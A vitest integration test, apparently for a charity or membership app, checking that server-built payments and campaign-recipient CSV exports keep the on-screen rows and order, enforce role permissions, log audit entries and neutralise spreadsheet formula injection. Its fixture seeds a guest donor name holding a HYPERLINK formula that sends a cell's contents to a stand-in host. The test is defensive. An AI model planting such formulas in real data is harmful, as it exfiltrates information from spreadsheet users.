import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { getTestDb, resetDb, testDbAvailable } from "./helpers.js";

const hasDb = await testDbAvailable();

/**
 * THE PAYMENTS AND CAMPAIGN-RECIPIENT CSVs ARE BUILT ON THE SERVER.
 *
 * Both were assembled in the browser with a writer that only quoted, so a name
 * typed as a formula at a guest checkout ran in the Treasurer's spreadsheet,
 * and neither left an Activity line. The server now builds each file from the
 * ids on screen, in their order, through the shared cell writer, and records
 * it as the other exports are recorded.
 */
describe.skipIf(!hasDb)("payments and campaign-recipient exports (integration)", () => {
  let db: Awaited<ReturnType<typeof getTestDb>>;
  let schema: typeof import("../../src/db/schema/index.js");
  let drizzle: typeof import("drizzle-orm");
  let donations: typeof import("../../src/services/donations.js");
  let campaigns: typeof import("../../src/services/campaigns.js");

  const actor = (role: string) => ({ id: "00000000-0000-4000-8000-0000000005ec", role }) as never;
  let memberGift: string;
  let guestGift: string;
  let subscription: string;
  let campaignId: string;
  let recipients: string[];

  beforeAll(async () => {
    db = await getTestDb();
    schema = await import("../../src/db/schema/index.js");
    drizzle = await import("drizzle-orm");
    donations = await import("../../src/services/donations.js");
    campaigns = await import("../../src/services/campaigns.js");
    await resetDb();
    const [ada] = await db.insert(schema.members).values({ email: "ada.okafor@example.org", firstName: "Ada", lastName: "Okafor" }).returning({ id: schema.members.id });
    // A member when she gave: "Member" in the file is a membership, not a record.
    await db.insert(schema.membershipPeriods).values({ memberId: ada!.id, startedAt: new Date("2020-01-01T00:00:00Z"), source: "harbour" });
    const rows = await db
      .insert(schema.contributions)
      .values([
        { memberId: ada!.id, type: "donation", amountPennies: 2500, status: "succeeded", metadata: { fund: "general" } },
        { memberId: null, type: "donation", amountPennies: 1500, status: "succeeded", metadata: { donorName: '=HYPERLINK("https://example.org/?"&B2,"Receipt")', donorEmail: "guest@example.org" } },
        { memberId: ada!.id, type: "subscription", amountPennies: 5000, status: "succeeded" },
      ])
      .returning({ id: schema.contributions.id });
    [memberGift, guestGift, subscription] = rows.map((r) => r.id) as [string, string, string];

    const [camp] = await db.insert(schema.emailCampaigns).values({ subject: "Spring newsletter", segment: "Active members", status: "sent" }).returning({ id: schema.emailCampaigns.id });
    campaignId = camp!.id;
    const recips = await db
      .insert(schema.emailRecipients)
      .values([
        { campaignId, memberId: ada!.id, email: "ada.okafor@example.org", status: "delivered" },
        { campaignId, email: "@risk.example.org", status: "bounced" },
        { campaignId, email: "left.out@example.org", status: "delivered" },
      ])
      .returning({ id: schema.emailRecipients.id });
    recipients = recips.map((r) => r.id);
  });
  afterAll(async () => resetDb());

  const auditRows = (action: string) => db.select().from(schema.auditLog).where(drizzle.eq(schema.auditLog.action, action));

  it("writes the payments on screen, in the screen's order, with a formula name made inert", async () => {
    const { csv, count } = await donations.exportPayments(actor("treasurer"), [guestGift, memberGift, "not-an-id"]);
    expect(count).toBe(2);
    const lines = csv.split("\n");
    expect(lines[0]).toBe("Date,Paid by,Email,Member,Kind,What,Event,Fund,Amount,Refunded,Status,Gift Aid");
    // The guest first, because the screen sent it first; the subscription was not on screen.
    expect(lines[1]).toContain(`"'=HYPERLINK(""https://example.org/?""&B2,""Receipt"")"`);
    expect(lines[1]).toContain("guest@example.org,Non-member");
    expect(lines[2]).toContain("Ada Okafor,ada.okafor@example.org,Member");
    expect(csv).not.toContain(subscription);
    expect(lines).toHaveLength(3);
  });

  it("records the payments export, and keeps it the money list's", async () => {
    expect((await auditRows("export.payments")).map((r) => r.detail)).toEqual([{ rows: 2, requested: 3 }]);
    await expect(donations.exportPayments(actor("registration_admin"), [memberGift])).rejects.toMatchObject({ code: "forbidden" });
    expect(await auditRows("export.payments")).toHaveLength(1);
  });

  it("writes the recipients the page shows, neutralised, and records it under the campaign", async () => {
    const { csv, count } = await campaigns.exportCampaignRecipients(actor("emails_admin"), campaignId, [recipients[1]!, recipients[0]!]);
    expect(count).toBe(2);
    expect(csv.split("\n")).toEqual(["Name,Email,Status", "Ada Okafor,ada.okafor@example.org,delivered", ",'@risk.example.org,bounced"]);
    const [entry] = await auditRows("export.campaign_recipients");
    expect(entry?.subjectLabel).toBe("Spring newsletter");
    expect(entry?.detail).toEqual({ campaignId, rows: 2 });
  });

  it("keeps the recipients the Emails section's", async () => {
    await expect(campaigns.exportCampaignRecipients(actor("treasurer"), campaignId, recipients)).rejects.toMatchObject({ code: "forbidden" });
    await expect(campaigns.exportCampaignRecipients(actor("emails_admin"), "00000000-0000-4000-8000-000000000000", recipients)).rejects.toMatchObject({ code: "not_found" });
  });
});
